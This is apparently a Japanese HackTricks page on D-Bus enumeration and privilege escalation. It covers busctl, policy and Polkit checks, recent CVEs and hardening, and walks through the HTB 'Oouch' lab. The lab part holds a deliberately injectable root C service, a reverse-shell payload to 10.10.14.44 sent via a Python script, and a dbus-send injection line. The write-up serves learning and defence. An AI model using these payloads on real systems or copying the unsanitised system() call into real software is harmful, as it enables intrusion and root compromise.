# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>D-Busの列挙とコマンドインジェクションによる権限昇格

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**GUIによる列挙**

D-Busは、Ubuntuデスクトップ環境においてプロセス間通信（IPC）の仲介役として利用されています。Ubuntuでは、複数のメッセージバスが同時に動作しています。システムバスは主に、**システム全体に関係するサービスを公開する特権サービス**によって利用され、ログイン中の各ユーザーにはセッションバスが用意されます。セッションバスは、そのユーザーだけに関係するサービスを公開します。ここでは、より高い権限（例: root）で実行されるサービスに関連するため、主にシステムバスに注目します。目的は権限昇格です。D-Busのアーキテクチャでは、各セッションバスに「ルーター」が存在し、クライアントが通信を希望するサービスのアドレスに基づいて、クライアントのメッセージを適切なサービスへ転送する役割を担います。<sup>[[1]](#references)</sup>

D-Busのサービスは、公開する**オブジェクト**と**インターフェース**によって定義されます。オブジェクトは一般的なOOP言語のクラスインスタンスに似ており、各インスタンスは**オブジェクトパス**によって一意に識別されます。ファイルシステムのパスに似たこのパスは、サービスが公開する各オブジェクトを一意に識別します。調査において重要なインターフェースの1つが**org.freedesktop.DBus.Introspectable**インターフェースで、Introspectという単一のメソッドを備えています。このメソッドは、オブジェクトがサポートするメソッド、シグナル、プロパティをXML形式で返します。ここではメソッドに注目し、プロパティとシグナルは省略します。

D-Busインターフェースとの通信には、2つのツールを使用しました。スクリプトからD-Busが公開するメソッドを簡単に呼び出せるCLIツールの**gdbus**と、[**D-Feet**](https://wiki.gnome.org/Apps/DFeet)、各バスで利用可能なサービスを列挙し、各サービスに含まれるオブジェクトを表示するために設計された、PythonベースのGUIツールです。

```bash
sudo apt-get install d-feet
```

**セッションバス**を調べる場合は、まず現在のアドレスを確認してください。

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

1枚目の画像には、D-Busシステムバスに登録されたサービスが表示されています。System Busボタンを選択した後、特に**org.debin.apt**が強調表示されています。D-Feetはこのサービスにオブジェクトを問い合わせ、2枚目の画像のように、選択したオブジェクトのインターフェース、メソッド、プロパティ、シグナルを表示します。各メソッドのシグネチャも詳しく表示されます。

特筆すべき機能として、サービスの**プロセスID（pid）** と**コマンドライン**が表示されます。サービスが昇格した権限で実行されているか確認できるため、調査上重要です。

**D-Feetではメソッドを呼び出すこともできます**。ユーザーがパラメーターとしてPython式を入力すると、D-FeetがそれをD-Bus型に変換してからサービスに渡します。

ただし、**メソッドによっては呼び出す前に認証が必要です**。そもそも認証情報なしで権限を昇格することが目的なので、こうしたメソッドは対象外とします。

また、一部のサービスは、特定の操作をユーザーに許可するかどうかを、org.freedeskto.PolicyKit1という別のD-Busサービスに問い合わせる点にも注意してください。

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**コマンドラインでの列挙**

### <span class="translation-source-anchor" id="list-service-objects"></span>サービスオブジェクトの一覧表示

次のコマンドで、開いているD-Busインターフェースを一覧表示できます。

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

**`(activatable)`** とマークされたサービスは、**まだ実行されていません**が、バスへのリクエストによってオンデマンドで起動できるため、特に注目すべきです。`busctl list`を見るだけで終わらせず、それらの名前を実際に実行されるバイナリと対応付けてください。

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

これにより、アクティベート可能な名前に対してどの`Exec=`パスが、どのユーザーとして起動するのかがすぐにわかります。バイナリやその実行チェーンの保護が不十分なら、非アクティブなサービスも権限昇格の経路になり得ます。

特権で動作するUSBイメージ作成サービスでは、そのシステムバス名を、イメージ書き込みアクションに対する**有効な**ポリシーと照合してください。古いベンダールールでは、管理用Unixグループにパスワードプロンプトなしで`ResultActive=yes`を付与している場合があります。現在のアカウントがそのグループに属していること、セッションがアクティブであること、ルールが実際に読み込まれていて上書きされていないこと、さらに、インストール済みのヘルパーが呼び出し元指定のソースパスと宛先パスを引き続き受け付けることを確認してください。サービス記述子や古いパッケージバージョンだけでは、任意のファイルにアクセスできる証拠にはなりません。アクティベーション記述子がないからといって、すでに実行中のサービスが存在しないとは限りません。イメージ書き込みメソッドを呼び出さずに、固定のポリシーファイルとサービスファイルを調べてください。[元のサービス分析](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)を参照してください。

#### <span class="translation-source-anchor" id="connections"></span>接続

[Wikipediaより:](https://en.wikipedia.org/wiki/D-Bus)プロセスがバスへの接続を確立すると、バスはその接続に _一意な接続名_ と呼ばれる特別なバス名を割り当てます。この種のバス名は不変です。接続が存在する限り変更されないことが保証されており、さらに重要なことに、バスの存続期間中に再利用されることはありません。つまり、同じプロセスがバスへの接続を切断して新たに接続し直したとしても、そのバス上の別の接続に同じ一意な接続名が割り当てられることはありません。一意な接続名は、通常は禁止されているコロン文字で始まるため、簡単に見分けられます。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>サービスオブジェクト情報

次に、インターフェースについて次のように情報を取得できます。

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

また、バス名を対応する`systemd`ユニットおよび実行ファイルのパスと照合してください。

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

これにより、権限昇格の調査で重要となる実務上の疑問に答えられます。**メソッド呼び出しが成功した場合、実際にどのバイナリとユニットがその処理を実行するのか？**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>サービスオブジェクトのインターフェース一覧

十分な権限が必要です。

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>サービスオブジェクトのインターフェースをイントロスペクトする

この例では、`tree`パラメーターを使って見つかった最新のインターフェースが選択されている点に注意してください（_前のセクションを参照_）。

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

インターフェース`htb.oouch.Block`のメソッド`.Block`（関心の対象となるもの）に注目してください。他の列にある「s」は、文字列を想定していることを示している可能性があります。

危険な操作を試す前に、まず**読み取り指向**のメソッド、またはリスクの低い別のメソッドで検証してください。これにより、構文が誤っている場合、到達可能だが拒否される場合、到達可能で許可される場合の3つを明確に切り分けられます。

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>D-Busメソッドをポリシーおよびアクションと照合する

イントロスペクションからは**何**を呼び出せるかは分かりますが、呼び出しが許可または拒否される**理由**までは分かりません。実際の権限昇格のトリアージでは、通常、次の**3つのレイヤーをまとめて**調べる必要があります。

1. どのバイナリとユニットが実際に実行されるかを把握するための**アクティベーションメタデータ**（`.service`ファイルまたは`SystemdService=`）。
2. 誰が`own`、`send_destination`、または`receive_sender`を行えるかを把握するための**D-Bus XMLポリシー**（`/etc/dbus-1/system.d/`、`/usr/share/dbus-1/system.d/`）。
3. デフォルトの認可モデル（`allow_active`、`allow_inactive`、`auth_admin`、`auth_self`、`org.freedesktop.policykit.imply`）を把握するための**Polkitアクションファイル**（`/usr/share/polkit-1/actions/*.policy`）。

便利なコマンド：

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

D-BusメソッドとPolkitアクションが1対1で対応すると**考えてはいけません**。同じメソッドでも、変更対象のオブジェクトや実行時のコンテキストによって異なるアクションが選ばれることがあります。そのため、実際には次の手順で進めます。

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose`を実行し、関連する`.policy`ファイルをgrepする
3. `busctl call`、`gdbus call`、または`dbusmap --enable-probes --null-agent`を使った、リスクの低い実環境プローブ

プロキシサービスや互換性サービスには特に注意が必要です。あらかじめ確立した独自の接続を介して別のD-Busサービスにリクエストを転送する**root権限で実行されるプロキシ**があると、バックエンドがすべての リクエストをUID 0からのものとして扱ってしまうおそれがあります。元の呼び出し元の身元が再検証されない場合は特にそうです。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>モニター／キャプチャインターフェース

十分な権限があれば（`send_destination`と`receive_sender`の権限だけでは不十分です）、**D-Bus通信をモニター**できます。

**通信**を**モニター**するには、**root権限が必要です。** root権限でも問題が解決しない場合は、[https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) および[https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)を確認してください。

> [!WARNING]
> D-Bus設定ファイルを、root以外のユーザーでも通信を**盗聴できるように**設定する方法をご存じでしたら、**ご連絡ください**!

モニターする方法はいくつかあります。

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

次の例では、インターフェース `htb.oouch.Block` を監視し、**メッセージ「**_**lalalalal**_**」を誤通信を通じて送信します**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

`monitor`の代わりに`capture`を使うと、Wiresharkで開ける**pcapng**ファイルに結果を保存できます。

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>ノイズをすべてフィルタリングする<a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

バス上の情報が多すぎる場合は、次のようにマッチルールを指定します。

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

複数のルールを指定できます。メッセージがルールの _いずれか_ に一致すると、そのメッセージが出力されます。たとえば次のようになります。

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

マッチルールの構文について詳しくは、[D-Busのドキュメント](http://dbus.freedesktop.org/doc/dbus-specification.html)を参照してください。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>詳細

`busctl`にはさらに多くのオプションがあります。[**こちらですべて確認できます**](https://www.freedesktop.org/software/systemd/man/busctl.html)。

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**脆弱なシナリオ**

HTB のホスト「oouch」内でユーザー **qtc** として、_/etc/dbus-1/system.d/htb.oouch.Block.conf_ にある**想定外の D-Bus 設定ファイル**を見つけることができます。:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

前述の設定からわかるように、この D-BUS 通信を介して情報を送受信するには、**ユーザー `root` または `www-data` である必要があります**。

Docker コンテナ **aeb4525789d8** 内でユーザー **qtc** として、ファイル _/code/oouch/routes.py._ に dbus 関連のコードがあります。注目すべきコードは次のとおりです。

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

ご覧のとおり、**D-Bus インターフェースに接続し**、「client_ip」を **「Block」関数**に送信しています。

D-Bus 接続のもう一方では、C でコンパイルされたバイナリが実行されています。このコードは、D-Bus 接続で**待ち受け**、IP アドレスを受信すると、**`system` 関数を介して iptables を呼び出し、指定された IP アドレスをブロックします**。\
**`system` の呼び出しには、意図的にコマンドインジェクションの脆弱性があります**。そのため、次のようなペイロードを使うとリバースシェルを作成できます。`;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>悪用する

このページの最後には、**D-Bus アプリケーションの完全な C コード**があります。その中の 91～97 行目で、**`D-Bus object path`** と **`interface name`** が**登録**されている方法を確認できます。この情報は、D-Bus 接続に情報を送信するために必要です。

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

また、57 行目を見ると、この D-Bus 通信に登録されている**唯一のメソッド**の名前は `Block`(_**そのため、次のセクションでは、ペイロードをサービスオブジェクト `htb.oouch.Block`、インターフェース `/htb/oouch/Block`、メソッド名 `Block` に送信します**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

次の Python コードは、`block_iface.Block(runme)` を介してペイロードを D-Bus 接続の `Block` メソッドに送信します（_前のコード部分から抜粋したものです_）。

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl と dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send` は「メッセージバス」にメッセージを送信するためのツールです。
- メッセージバス – アプリケーション間の通信を容易にするためにシステムで使われるソフトウェアです。メッセージキュー（メッセージを順番に並べるもの）に関連していますが、メッセージバスではサブスクリプションモデルでメッセージを送信し、さらに非常に高速です。
- 「-system」タグは、（デフォルトの）セッションメッセージではなく、システムメッセージであることを示すために使われます。
- 「–print-reply」タグは、メッセージを適切に表示し、返信があれば人間が読みやすい形式で受け取るために使われます。
- 「–dest=Dbus-Interface-Block」は、Dbus インターフェースのアドレスです。
- 「–string:」は、インターフェースに送信するメッセージの型です。double、bytes、booleans、int、objpath など、メッセージの送信にはいくつかの形式があります。このため、「オブジェクトパス」は、ファイルのパスを D-Bus インターフェースに渡したいときに役立ちます。この場合、特殊ファイル（FIFO）を使って、ファイル名としてインターフェースにコマンドを渡すことができます。「string:;」は、FIFO のリバースシェルファイル／コマンドを配置したオブジェクトパスを再度呼び出すためのものです。

_`htb.oouch.Block.Block`では、最初の部分（`htb.oouch.Block`）がサービスオブジェクトを参照し、最後の部分（`.Block`）がメソッド名を参照することに注意してください。_

### <span class="translation-source-anchor" id="c-code"></span>Cコード

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>自動列挙支援ツール（2023～2025年）

`busctl`/`gdbus`を使って大規模な D-Bus 攻撃対象領域を手動で列挙するのは、すぐに骨の折れる作業になります。ここ数年にリリースされた2つの小規模な FOSS ユーティリティを使えば、レッドチームや CTF での作業を効率化できます。

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap（「D-Bus の Nmap」）
* 作者：@taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* C で書かれた、単一の静的バイナリ（50 kB 未満）です。すべてのオブジェクトパスをたどり、`Introspect` XML を取得して、所有する PID/UID に対応付けます。<sup>[[5]](#references)</sup>
* 便利なフラグ：
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* このツールは、保護されていない既知の名前に`!`を付けます。これにより、*乗っ取り*可能なサービスや、非特権シェルから到達できるメソッド呼び出しがすぐに分かります。

### uptux.py
* 作者：@initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* Python のみで書かれたスクリプトで、systemd ユニット内の*書き込み可能な*パス**と**、許可範囲が広すぎる D-Bus ポリシーファイル（例：`send_destination="*"`）を探します。<sup>[[6]](#references)</sup>
* 簡単な使い方：
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* D-Bus モジュールは以下のディレクトリを検索し、一般ユーザーがなりすましたり乗っ取ったりできるサービスを強調表示します。
  * `/etc/dbus-1/system.d/` および `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/`（ベンダーによる上書き設定）

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>注目すべき D-Bus 権限昇格の脆弱性（2024～2025年）

最近公開された CVE をチェックしておくと、カスタムコードにある同様の安全でないパターンを見つけるのに役立ちます。最近の良い例を2つ紹介します。<sup>[[2]](#references)[[3]](#references)</sup>

| 年 | CVE | コンポーネント | 根本原因 | 攻撃側の視点からの教訓 |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | root 権限で実行されるサービスは、非特権ユーザーが再設定できる D-Bus インターフェースを公開しており、攻撃者が制御するマクロ動作の読み込みも可能でした。 | デーモンがシステムバス上で**デバイス／プロファイル／設定の管理**を公開している場合、書き込み可能な設定やマクロ機能は、単なる「設定」ではなくコード実行の手段として扱ってください。 |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | root 権限で実行される互換性プロキシは、元の呼び出し元のセキュリティコンテキストを保持せずにバックエンドサービスへリクエストを転送していたため、バックエンドはプロキシを UID 0 として信頼していました。 | **プロキシ／ブリッジ／互換性**を提供する D-Bus サービスは、別種のバグとして扱ってください。特権付きの呼び出しを中継する場合、呼び出し元の UID／Polkit コンテキストがバックエンドにどう伝わるかを確認してください。 |

注目すべきパターン：
1. サービスが**システムバス上で root として実行**されている。
2. **認可チェックがない**か、チェックが**誤った対象**に対して行われている。
3. 到達可能なメソッドが、最終的にシステムの状態を変更する。たとえば、パッケージのインストール、ユーザー／グループの変更、ブートローダー設定、デバイスプロファイルの更新、ファイルへの書き込み、コマンドの直接実行など。

`dbusmap --enable-probes`または手動の`busctl call`を使ってメソッドに到達可能かを確認し、次にサービスのポリシー XML と Polkit アクションを調べて、実際に**どの対象**が認可されているかを把握してください。

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>強化と検知のクイック対策

* 全ユーザーが書き込み可能なポリシー、または*送信／受信*を許可するポリシーを検索します：
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* 危険なメソッドには Polkit を必須にします。*root*プロキシであっても、自身の PID ではなく、*呼び出し元*の PID を`polkit_authority_check_authorization_sync()`に渡す必要があります。
* 長時間実行するヘルパーでは権限を落とします（バスへの接続後、`sd_pid_get_owner_uid()`を使って名前空間を切り替えます）。
* サービスを削除できない場合は、少なくとも専用の Unix グループに*範囲を限定*し、その XML ポリシーでアクセスを制限してください。
* ブルーチーム：`busctl capture > /var/log/dbus_$(date +%F).pcapng`でシステムバスをキャプチャし、Wireshark にインポートして異常を検知します。

---

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Ubuntu デスクトップにおける USBCreator の D-Bus 権限昇格](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752：D-Bus サービスがあらゆる非特権ユーザーによる設定を許可](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy：Deepin D-Bus プロキシサービスの認証バイパス（CVE-2025-23222）](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus - Wikipedia](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap - 「D-Bus 向け Nmap」](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - D-Bus ドキュメント](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
